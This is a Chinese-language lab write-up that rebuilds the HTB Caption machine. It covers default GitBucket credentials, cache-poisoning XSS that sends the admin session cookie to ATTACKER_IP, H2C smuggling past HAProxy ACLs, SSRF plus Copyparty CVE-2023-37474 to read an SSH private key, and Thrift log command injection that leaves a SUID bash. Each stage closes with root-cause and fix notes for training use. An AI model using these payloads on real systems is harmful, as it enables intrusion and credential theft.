# Caption — 攻击链母稿

<!-- TTP-WRITEUP:COMMON:BEGIN -->

本案例是对 HTB Caption 的单机 Linux Docker 教学重建。目标域名统一使用 `caption.ttp`。将目标地址加入攻击机 hosts：

    <TARGET_IP> caption.ttp

对外入口为 SSH 22/tcp、Caption Portal 80/tcp 和 GitBucket 8080/tcp。Varnish、Flask、Copyparty 与 Thrift 仅监听目标本机 loopback。

先枚举公开服务：

    nmap -Pn -sC -sV -p 22,80,8080 caption.ttp

本 Lab 有四个阶段 Flag。Web 与 Proxy 是 TryToPwn 增加的教学 checkpoint；User 与 Root 对应 Linux 运维账户和容器内系统管理员的权限边界。它们不是 HTB 原题额外的 Flag。

原题公开资料没有提供完整的 Caption Portal Flask 源码。Portal 业务路由和普通数据由本 Lab 根据公开 Writeup 重建；GitBucket、HAProxy、Varnish、Copyparty、Apache Thrift 使用真实上游组件。目标内的 Playwright 管理员浏览器是为了让原题中管理员访问被污染页面的行为在单容器环境内稳定复现而加入的 TTP 机制。

<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN web -->

## Web 阶段：GitBucket 历史凭据与共享缓存投毒

### 1. 使用 GitBucket 默认凭据访问私有仓库

访问 GitBucket：

    http://caption.ttp:8080/

原题发布时的 GitBucket 使用默认管理员凭据 `root:root`，并且两个仓库不是公开仓库。这个初始状态与后来 HTB 修补后的状态不同：修补后仓库被设为公开，默认凭据也被移除。本 Lab 复现原题发布时的入口。

克隆 Caption-Portal：

    git clone http://root:root@caption.ttp:8080/git/root/Caption-Portal.git
    cd Caption-Portal
    git log --oneline --all

查看初始提交中的 HAProxy 配置：

    git show <initial-commit>:config/haproxy/haproxy.cfg

初始提交中的 HAProxy 用户列表保存了 Margo 的门户认证口令。后续的 `Update access control` 提交删除了这项配置，因此只查看最新版本会错过凭据。

使用初始提交中恢复的口令登录门户：

    Username: margo
    Password: <从初始提交恢复的口令>

Margo 是普通运维账户。登录后可以查看防火墙、路由器和服务台页面，但没有 Supervisor 权限。页面由 Flask 应用和 SQLite 数据库实际提供，不是静态 HTML 演示。

### 2. 识别 Varnish 缓存与未参与缓存键的请求头

查看门户中的 Firewalls 页面：

    http://caption.ttp/firewalls

响应会经过 Varnish。该页面的响应可缓存约 120 秒，而 Varnish 默认缓存键使用请求 Host 和 URL，不会自动把 `X-Forwarded-Host` 纳入缓存键。

Firewalls 页面会把 `X-Forwarded-Host` 的值插入脚本标签的 `src` 属性。模板没有对这个值进行 HTML 属性上下文编码。攻击者因此可以改变页面的 HTML 结构，而缓存层又会把这份响应交给之后访问同一 URL 的其他用户。

先在攻击机启动 HTTP 回调接收端：

    python3 -m http.server 8000

等待旧缓存对象失效，或调用目标的缓存清理方法：

    curl -i -X XCGFULLBAN http://caption.ttp/

使用 Margo 的 session Cookie 请求完全相同的 `/firewalls` URL，并注入能够关闭原脚本标签、触发图片错误事件、再补上脚本标签的内容：

    curl -i \
      -b 'session=<MARGO_JWT>' \
      -H "X-Forwarded-Host: xss\"></script><img src=x onerror=\"location='http://ATTACKER_IP:8000/?session='+document.cookie\"><script src=\"" \
      http://caption.ttp/firewalls

检查响应中是否出现注入内容，以及响应头是否显示缓存 MISS。随后管理员浏览器会以 Supervisor 身份登录，并周期性访问同一个 `/firewalls` URL。由于缓存键不包含 `X-Forwarded-Host`，管理员拿到的是攻击者写入的缓存对象。

脚本事件会把管理员浏览器中的 `session` Cookie 发送到攻击机。该 Cookie 没有设置 HttpOnly，因此可被页面脚本读取。等待攻击机 HTTP 服务记录管理员的请求，提取其中的完整 JWT。

### 3. 使用管理员 JWT 读取审计记录

门户将 Web checkpoint 放在 Supervisor 的网络审计记录中。使用管理员 JWT 访问：

    curl -i -H 'Cookie: session=<ADMIN_JWT>' \
      http://caption.ttp/admin/audit

在 `network-review` 审计记录中取得 Web 阶段 Flag。这个审计记录是 TTP 增加的教学 checkpoint，不是原题的 Flag。

### 漏洞根因与修复

成立条件包括：请求头能影响后端响应、该请求头没有参与缓存键、响应会被共享缓存，以及更高权限用户会请求同一个缓存对象。缺少其中任一条件，跨用户影响都可能不成立。

不要把未受信任的转发请求头直接拼入 HTML。应由可信代理覆盖客户端传入的转发头，并在输出时按 HTML 属性上下文正确编码。对于缓存，应明确声明哪些请求头会改变响应，并将其纳入缓存键，或对个性化响应禁用共享缓存。会话 Cookie 还应设置 HttpOnly，降低脚本读取会话凭据的能力。

<!-- TTP-WRITEUP:STAGE:END web -->

<!-- TTP-WRITEUP:STAGE:BEGIN proxy -->

## Proxy 阶段：H2C Upgrade 隧道绕过 HAProxy ACL

### 1. 验证普通 HTTP 访问被拒绝

使用上阶段获取的管理员 JWT。直接访问以下路径时，HAProxy 会在前端拒绝请求：

    curl -i -H 'Cookie: session=<ADMIN_JWT>' http://caption.ttp/logs
    curl -i -H 'Cookie: session=<ADMIN_JWT>' http://caption.ttp/download

本 Lab 的发布状态已经包含双斜杠路径修复，因此普通的 `//logs` 绕过也会被拒绝。

### 2. 使用 h2csmuggler 建立 H2C 隧道

H2C Upgrade 先通过 HTTP/1.1 建立连接，再在同一连接上切换到明文 HTTP/2。HAProxy 将 Upgrade 请求转发给支持 HTTP/2 的 Varnish 后端。隧道建立后，后续 HTTP/2 请求由后端处理，不会重新经过 HAProxy 对初始 HTTP/1.1 请求执行的路径 ACL。

获取 BishopFox 的工具：

    git clone https://github.com/BishopFox/h2csmuggler.git
    cd h2csmuggler
    python3 -m pip install h2

验证代理是否允许 H2C Upgrade：

    python3 h2csmuggler.py -x http://caption.ttp --test

使用管理员 Cookie 通过隧道访问 Logs 页面：

    python3 h2csmuggler.py \
      -x http://caption.ttp \
      http://caption.ttp/logs \
      -H 'Cookie: session=<ADMIN_JWT>'

Logs 页面提供 SSH、Firewall、Zookeeper 和 Hadoop 日志目录的下载链接。通过同一隧道调用 Portal 的下载功能，读取 SSH 日志目录：

    python3 h2csmuggler.py \
      -x http://caption.ttp \
      'http://caption.ttp/download?url=http://127.0.0.1:3923/ssh_logs' \
      -H 'Cookie: session=<ADMIN_JWT>'

响应是 Copyparty 的目录列表。继续读取其中的 `auth.log`：

    python3 h2csmuggler.py \
      -x http://caption.ttp \
      'http://caption.ttp/download?url=http://127.0.0.1:3923/ssh_logs/auth.log' \
      -H 'Cookie: session=<ADMIN_JWT>'

在 SSH 审计文件中找到 TTP 添加的 Proxy checkpoint Flag。

### H2C 隧道的安全边界

H2C 本身不是漏洞。只有当边缘代理依赖初始请求执行访问控制，却又把升级后的 HTTP/2 请求交给另一个具有不同路由或 ACL 规则的后端时，隧道才可能形成访问控制绕过。

修复时应在边缘代理终止或拒绝不需要的 Upgrade 请求，不要盲目转发用户提供的 `Connection` 与 `Upgrade` 头。若后端确实需要 H2C，应在后端同样实施访问控制，并验证协议升级前后路由、身份和权限规则保持一致。本阶段是 H2C request tunneling，不是 CL.TE、TE.CL 或 Transfer-Encoding 混淆。

<!-- TTP-WRITEUP:STAGE:END proxy -->

<!-- TTP-WRITEUP:STAGE:BEGIN user -->

## User 阶段：SSRF 与 Copyparty CVE-2023-37474

### 1. 从下载功能访问内部文件服务

Logs 页面的下载入口由 Flask 服务端发起 HTTP 请求。请求目标由 URL 参数决定，因此这项功能并不局限于访问公开网站。通过管理员 Cookie，可以让后端访问只绑定在目标本机 loopback 的 Copyparty 服务：

    http://127.0.0.1:3923/

Copyparty 以 Margo 身份运行，只把 `/home/margo/logs` 配置为只读卷。只读卷不代表进程被限制在该目录中；操作系统权限仍决定进程能够读取哪些文件。

### 2. 利用 Copyparty 路径遍历读取 SSH 私钥

目标固定使用 Copyparty 1.8.1。此版本低于 1.8.2，受 CVE-2023-37474 影响。漏洞位于 `.cpr` 子路径：经过编码的绝对路径可以逃出配置的 Web 卷，读取 Copyparty 进程本身有权限访问的文件。

通过 Portal 的 SSRF 功能读取 Margo 的 ECDSA 私钥。注意 URL 中的斜杠需要经过双重编码，才能穿过 H2C 工具、Flask 查询参数解析和 Copyparty 的路径解析：

    python3 h2csmuggler.py \
      -x http://caption.ttp \
      'http://caption.ttp/download?url=http://127.0.0.1:3923/.cpr/%252Fhome%252Fmargo%252F.ssh%252Fid_ecdsa' \
      -H 'Cookie: session=<ADMIN_JWT>'

将返回的 OpenSSH 私钥保存到攻击机：

    chmod 600 margo_id_ecdsa

使用密钥登录 Margo：

    ssh -i margo_id_ecdsa margo@caption.ttp

读取普通运维账户的 Flag：

    cat /home/margo/user.txt

### 文件读取的权限边界

CVE-2023-37474 允许读取 Copyparty 进程在操作系统权限范围内能够访问的文件，不会自动提升进程身份。Copyparty 以 Margo 身份运行，因此它能够读取 Margo 的 SSH 私钥，却不能读取 root-only 的 `/root/root.txt`。

修复方式是升级到 Copyparty 1.8.2 或更高版本，并避免让文件服务进程持有超出业务需要的文件权限。对服务端下载功能，应限制目标协议、主机、端口和重定向行为；仅检查 URL 字符串是否以 `http://` 开头并不能构成 SSRF 防护。

<!-- TTP-WRITEUP:STAGE:END user -->

<!-- TTP-WRITEUP:STAGE:BEGIN root -->

## Root 阶段：Apache Thrift 日志处理命令注入

### 1. 从 SSH 本地端口转发发现 Thrift 服务

Margo 的 SSH 配置允许建立到本机 Thrift 服务的本地端口转发。将目标的 loopback TCP/9090 映射到攻击机：

    ssh -i margo_id_ecdsa -L 9090:127.0.0.1:9090 margo@caption.ttp

GitBucket 中的 Logservice 仓库需要使用 GitBucket 默认凭据克隆：

    git clone http://root:root@caption.ttp:8080/git/root/Logservice.git
    cd Logservice

`log_service.thrift` 定义了 `ReadLogFile(filePath)` 方法。Go 实现会打开调用者指定的日志文件，逐行读取，并从记录中提取 IP 地址和 JSON 格式的 User-Agent 字段。

### 2. 理解易受攻击的日志处理逻辑

服务端把解析出的 IP 和 User-Agent 拼入一条 shell 命令，并通过 `/bin/sh -c` 执行。问题不在于 Thrift 协议本身，而在于程序把日志数据当成 shell 程序文本的一部分。

IP 正则只允许数字和点，因此主要的注入位置是 `"user-agent":"([^"]+)"` 的捕获组。该表达式只排除双引号，不会过滤单引号、分号或 shell 注释符。

### 3. 通过 Thrift 调用触发命令

在攻击机生成 Python 客户端代码：

    thrift -r --gen py log_service.thrift

在 `gen-py` 目录中创建 `client.py`：

    import sys
    from thrift.transport import TSocket, TTransport
    from thrift.protocol import TBinaryProtocol
    from log_service import LogService

    transport = TSocket.TSocket("127.0.0.1", 9090)
    transport = TTransport.TBufferedTransport(transport)
    protocol = TBinaryProtocol.TBinaryProtocol(transport)
    client = LogService.Client(protocol)
    transport.open()
    try:
        print(client.ReadLogFile(sys.argv[1]))
    finally:
        transport.close()

在 Margo 主机上创建可写日志文件，例如 `/tmp/ttp.log`：

    10.10.10.10 "user-agent":"test'; cp /bin/bash /tmp/ttpbash; chmod 6777 /tmp/ttpbash #"

通过 SSH 隧道调用服务：

    python3 client.py /tmp/ttp.log

Thrift 服务以 root 身份运行，因此复制出的 Bash 文件归 root 所有，并带有 SUID/SGID 权限。返回 Margo 会话，执行：

    /tmp/ttpbash -p
    id
    cat /root/root.txt

取得容器内系统管理员的 Root Flag。

### 根因与修复

把用户可控字段拼接进 shell 命令是根本原因。对这类日志处理，优先使用 Go 的文件和字符串 API 完成格式化，完全避免调用 shell。如果确实需要启动外部程序，应使用固定可执行文件和独立参数数组，不要把用户输入拼成命令字符串。即使字段经过 JSON 解析，也不意味着它已经适合 shell 上下文；JSON 语法与 shell 引号规则是两套完全不同的解析机制。

本阶段取得的是容器内 root 权限，不涉及 Docker socket、宿主机挂载或容器逃逸。

<!-- TTP-WRITEUP:STAGE:END root -->
